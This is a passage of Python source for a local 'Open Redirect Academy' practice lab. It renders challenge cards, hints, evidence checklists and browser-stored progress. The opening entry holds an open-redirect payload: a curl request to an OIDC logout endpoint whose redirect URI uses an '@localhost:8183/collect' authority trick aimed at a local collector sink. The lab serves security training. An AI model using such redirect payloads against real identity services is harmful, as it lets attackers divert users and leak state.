            f"curl -i '{IDP}/logout?client_id=academy-client"
            f"&post_logout_redirect_uri={_enc(PORTAL + '@localhost:8183/collect?case=academy-oidc')}"
            "&id_token_hint=ACADEMY-LOGOUT-HINT-NOT-A-REAL-TOKEN&state=training'"
        ),
        (
            f"{IDP}/logout?client_id=academy-client"
            f"&post_logout_redirect_uri={_enc(PORTAL + '@localhost:8183/collect?case=academy-oidc')}"
            "&id_token_hint=ACADEMY-LOGOUT-HINT-NOT-A-REAL-TOKEN&state=training"
        ),
        ("Compare the registered post-logout URI with the supplied one structurally.",
         "The id_token_hint here is a synthetic training marker, not a real token.",
         "Retest the secure mode, which requires an exact registered post-logout URI."),
        ("Supplied post-logout URI", "Prefix vs exact comparison", "Returned state and final origin"),
        (
            f"{IDP}/logout?client_id=academy-client&mode=secure"
            f"&post_logout_redirect_uri={_enc(PORTAL + '@localhost:8183/collect?case=academy-oidc')}"
            "&id_token_hint=ACADEMY-LOGOUT-HINT-NOT-A-REAL-TOKEN&state=training"
        ),
    ),
)


def render_academy_html() -> str:
    """Render a local practice path without publishing evaluator labels."""
    cards: list[str] = []
    for item in CHALLENGES:
        hints = "".join(f"<li hidden>{escape(hint)}</li>" for hint in item.hints)
        evidence = "".join(
            f'<label class="evidence-item"><input type="checkbox"> {escape(point)}</label>'
            for point in item.evidence
        )
        request = escape(item.request_example)
        open_link = (
            f'<a class="open-probe" href="{escape(item.open_url, quote=True)}" target="_blank" rel="noopener">Open probe target</a>'
            if item.open_url
            else '<span class="muted">Run the request recipe from a terminal.</span>'
        )
        control_label = (
            "Repeat the fixed-destination comparison"
            if item.challenge_id == "fixed-external"
            else "Retest the mitigation implementation"
        )
        control_retest = (
            f'<a class="control-link" href="{escape(item.control_url, quote=True)}" target="_blank" rel="noopener" hidden>{control_label}</a>'
            if item.control_url
            else f'<details class="control-recipe" hidden><summary>{control_label}</summary><pre><code>{escape(item.control_request_example or "")}</code></pre><button type="button" class="copy-control">Copy mitigation request</button></details>'
        )
        cards.append(
            f'''<article class="challenge panel" data-challenge="{escape(item.challenge_id)}"
                data-level="{item.level}" data-surface="{escape(item.surface.lower())}"
                data-search="{escape((item.title + ' ' + item.objective + ' ' + item.runtime + ' ' + item.surface).lower(), quote=True)}">
                <div class="challenge-meta"><span>LEVEL {item.level}</span><span>{escape(item.difficulty)}</span><span>{escape(item.runtime)}</span></div>
                <h2>{escape(item.title)}</h2><p>{escape(item.objective)}</p>
                <dl class="challenge-facts"><div><dt>Method</dt><dd>{escape(item.method)}</dd></div>
                <div><dt>Input surface</dt><dd>{escape(item.surface)}</dd></div>
                <div><dt>Route</dt><dd><code>{escape(item.route)}</code></dd></div></dl>
                <details class="request-box"><summary>Request recipe</summary><pre><code>{request}</code></pre>
                <button type="button" class="copy-request">Copy request</button></details>
                <div class="challenge-actions">{open_link}</div>
                <section class="hint-box"><h3>Progressive hints</h3><ol class="hints">{hints}</ol>
                <button type="button" class="reveal-hint">Reveal next hint</button></section>
                <section class="evidence-box"><h3>Evidence checklist</h3>{evidence}</section>
                <section class="finding-box"><h3>Record your finding</h3>
                <p class="muted finding-note">Self-reported and stored only in this browser. No answer key is loaded, so nothing is auto-graded.</p>
                <label class="finding-label">Your conclusion
                <select class="finding-select">
                <option value="">Not yet investigated</option>
                <option value="reached">I reached the controlled sink (input-controlled)</option>
                <option value="contained">Destination stayed on an allowed origin / request rejected</option>
                <option value="fixed">Destination stayed fixed regardless of input</option>
                <option value="revisit">Inconclusive — needs another pass</option>
                </select></label></section>
                <div class="challenge-footer"><button type="button" class="complete-challenge">Mark completed</button>
                {control_retest}</div>
            </article>'''
        )

    level_options = "".join(
        f'<option value="{level}">Level {level}</option>' for level in range(7)
    )
    return f'''<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Open Redirect Academy · Practice Path</title><link rel="stylesheet" href="/static/style.css">
    <link rel="stylesheet" href="/static/academy.css"></head>
    <body><main class="shell"><p class="eyebrow">LOCAL PRACTICE GUIDE</p><h1>Open Redirect Academy</h1>
    <p class="muted">Seven learning levels · {len(CHALLENGES)} exercises · Easy, Medium, High and Hard · Python, Node.js 22, Java 21, .NET 10 and Spring Boot 4.2.1 fixtures</p>
    <section class="panel method-panel"><h2>How to work an exercise</h2>
    <ol class="method-steps">
    <li>Copy the request recipe and run it, or open the probe target in a browser.</li>
    <li>Capture evidence: status, the destination header or DOM sink, the browser's final origin, and any controlled sink event.</li>
    <li>Tick the evidence checklist, then record the outcome you observed.</li>
    <li>Retest the paired mitigation control and compare the two responses.</li>
    </ol>
    <dl class="level-legend">
    <div><dt>Level 0</dt><dd>Easy · direct query redirects and parameter discovery</dd></div>
    <div><dt>Level 1</dt><dd>Medium · forms, JSON, headers, auth return values and alternative response surfaces</dd></div>
    <div><dt>Level 2</dt><dd>Medium · parsing ambiguity, HTTP methods and weak allowlists</dd></div>
    <div><dt>Level 3</dt><dd>High · decoding, browser normalization, chains and DOM navigation sinks</dd></div>
    <div><dt>Level 4</dt><dd>Hard · identity-service protocol flows (OAuth, OIDC, SAML RelayState) and parser differentials</dd></div>
    <div><dt>Levels 5–6</dt><dd>Hard · Java, ASP.NET Core and Spring Boot framework URL-validation fixtures</dd></div>
    </dl></section>
    <section class="panel progress-panel"><div class="progress-heading"><h2>Your local progress</h2><strong id="progress-label">0 / {len(CHALLENGES)} completed</strong></div>
    <progress id="course-progress" value="0" max="{len(CHALLENGES)}"></progress>
    <p class="muted">Progress is self-reported and saved only in this browser. It is not an automatic assessment; no account or server-side learner profile is created.</p>
    <button type="button" id="reset-progress" class="secondary-button">Reset progress</button></section>
    <section class="panel filters"><label>Search <input id="challenge-search" type="search" placeholder="Search topics, surfaces or runtimes"></label>
    <label>Level <select id="level-filter"><option value="all">All levels</option>{level_options}</select></label>
    <label>Input surface <select id="surface-filter"><option value="all">All surfaces</option>
    <option value="query">Query parameter</option><option value="post">POST body</option><option value="header">Header</option>
    <option value="validation">URL validation</option><option value="browser">Browser / DOM</option><option value="protocol">Protocol flow</option><option value="runtime">Runtime / framework</option></select></label>
    <span id="visible-count" class="muted">{len(CHALLENGES)} challenges</span></section>
    <section id="challenge-list" class="challenge-grid">{''.join(cards)}</section>
    <section class="panel"><h2>Service links</h2><p><a href="/">Target portal inventory</a> · <a href="http://localhost:8185/" target="_blank" rel="noopener">Node.js parser lab</a> · <a href="http://localhost:8186/" target="_blank" rel="noopener">Java URI parser lab</a> · <a href="http://localhost:8187/" target="_blank" rel="noopener">ASP.NET Core lab</a> · <a href="http://localhost:8188/" target="_blank" rel="noopener">Spring Boot lab</a></p>
    <p class="muted">The practice path intentionally does not publish expected labels or scanner score data. The ground-truth manifest remains a local evaluation resource.</p></section>
    </main><script>
    (() => {{
      const key = 'open-redirect-academy-progress-v2';
      const findingsKey = 'open-redirect-academy-findings-v1';
      const cards = [...document.querySelectorAll('.challenge')];
      const read = () => {{ try {{ return new Set(JSON.parse(localStorage.getItem(key) || '[]')); }} catch (_) {{ return new Set(); }} }};
      const write = (done) => {{ try {{ localStorage.setItem(key, JSON.stringify([...done])); }} catch (_) {{ /* progress remains usable for this page load */ }} }};
      const readFindings = () => {{ try {{ return JSON.parse(localStorage.getItem(findingsKey) || '{{}}'); }} catch (_) {{ return {{}}; }} }};
      const writeFindings = (data) => {{ try {{ localStorage.setItem(findingsKey, JSON.stringify(data)); }} catch (_) {{ /* findings remain usable for this page load */ }} }};
      let findings = readFindings();
      const validIds = new Set(cards.map(card => card.dataset.challenge));
      let done = new Set([...read()].filter(id => validIds.has(id)));
      const progressLabel = document.querySelector('#progress-label');
      const progress = document.querySelector('#course-progress');
      const refresh = () => {{
        progress.value = done.size;
        progressLabel.textContent = `${{done.size}} / ${{cards.length}} completed`;
        cards.forEach(card => {{
          const id = card.dataset.challenge;
          card.classList.toggle('is-complete', done.has(id));
          const button = card.querySelector('.complete-challenge');
          button.textContent = done.has(id) ? 'Completed · undo' : 'Mark completed';
          const controlLink = card.querySelector('.control-link');
          const controlRecipe = card.querySelector('.control-recipe');
          if (controlLink) controlLink.hidden = !done.has(id);
          if (controlRecipe) controlRecipe.hidden = !done.has(id);
        }});
      }};
      cards.forEach(card => {{
        const id = card.dataset.challenge;
        const finding = card.querySelector('.finding-select');
        if (finding) {{
          if (findings[id]) finding.value = findings[id];
          card.classList.toggle('has-finding', !!finding.value);
          finding.addEventListener('change', () => {{
            if (finding.value) {{ findings[id] = finding.value; }} else {{ delete findings[id]; }}
            writeFindings(findings);
            card.classList.toggle('has-finding', !!finding.value);
          }});
        }}
        card.querySelector('.complete-challenge').addEventListener('click', () => {{
          const id = card.dataset.challenge;
          done.has(id) ? done.delete(id) : done.add(id);
          write(done); refresh();
        }});
        card.querySelector('.reveal-hint').addEventListener('click', (event) => {{
          const next = [...card.querySelectorAll('.hints li[hidden]')][0];
          if (next) next.hidden = false;
          if (!card.querySelector('.hints li[hidden]')) {{ event.currentTarget.disabled = true; event.currentTarget.textContent = 'All hints shown'; }}
        }});
        card.querySelector('.copy-request').addEventListener('click', async (event) => {{
          const value = card.querySelector('.request-box pre code').textContent;
          try {{ await navigator.clipboard.writeText(value); event.currentTarget.textContent = 'Copied'; }}
          catch (_) {{ event.currentTarget.textContent = 'Select and copy the request above'; }}
        }});
        const controlCopy = card.querySelector('.copy-control');
        if (controlCopy) controlCopy.addEventListener('click', async (event) => {{
          const value = card.querySelector('.control-recipe pre code').textContent;
          try {{ await navigator.clipboard.writeText(value); event.currentTarget.textContent = 'Copied'; }}
          catch (_) {{ event.currentTarget.textContent = 'Select and copy the mitigation request'; }}
        }});
      }});
      const applyFilters = () => {{
        const text = document.querySelector('#challenge-search').value.trim().toLowerCase();
        const level = document.querySelector('#level-filter').value;
        const surface = document.querySelector('#surface-filter').value;
        let visible = 0;
        cards.forEach(card => {{
          const levelMatch = level === 'all' || card.dataset.level === level;
          const surfaceText = card.dataset.surface;
          const surfaceMatch = surface === 'all' ||
            (surface === 'query' && surfaceText.includes('query')) ||
            (surface === 'post' && (surfaceText.includes('post') || surfaceText.includes('json'))) ||
            (surface === 'header' && surfaceText.includes('header')) ||
            (surface === 'validation' && (surfaceText.includes('validation') || surfaceText.includes('uri authority') || surfaceText.includes('uri resolution'))) ||
            (surface === 'browser' && (surfaceText.includes('dom') || surfaceText.includes('meta refresh') || surfaceText.includes('normalization'))) ||
            (surface === 'protocol' && ['oauth', 'oidc', 'relaystate', 'post_logout', 'saml', 'return value', 'multi-hop'].some(token => surfaceText.includes(token))) ||
            (surface === 'runtime' && ['java', 'node', 'asp.net', 'spring boot'].some(runtime => card.querySelector('.challenge-meta').textContent.toLowerCase().includes(runtime)));
          const textMatch = !text || card.dataset.search.includes(text);
          const show = levelMatch && surfaceMatch && textMatch;
          card.hidden = !show;
          if (show) visible += 1;
        }});
        document.querySelector('#visible-count').textContent = `${{visible}} challenges`;
      }};
      document.querySelector('#challenge-search').addEventListener('input', applyFilters);
      document.querySelector('#level-filter').addEventListener('change', applyFilters);
      document.querySelector('#surface-filter').addEventListener('change', applyFilters);
      document.querySelector('#reset-progress').addEventListener('click', () => {{
        if (!window.confirm('Reset all practice progress and recorded findings in this browser?')) return;
        done = new Set(); write(done);
        findings = {{}}; writeFindings(findings);
        cards.forEach(card => {{
          const select = card.querySelector('.finding-select');
          if (select) {{ select.value = ''; card.classList.remove('has-finding'); }}
        }});
        refresh();
      }});
      refresh(); applyFilters();
    }})();
    </script></body></html>'''
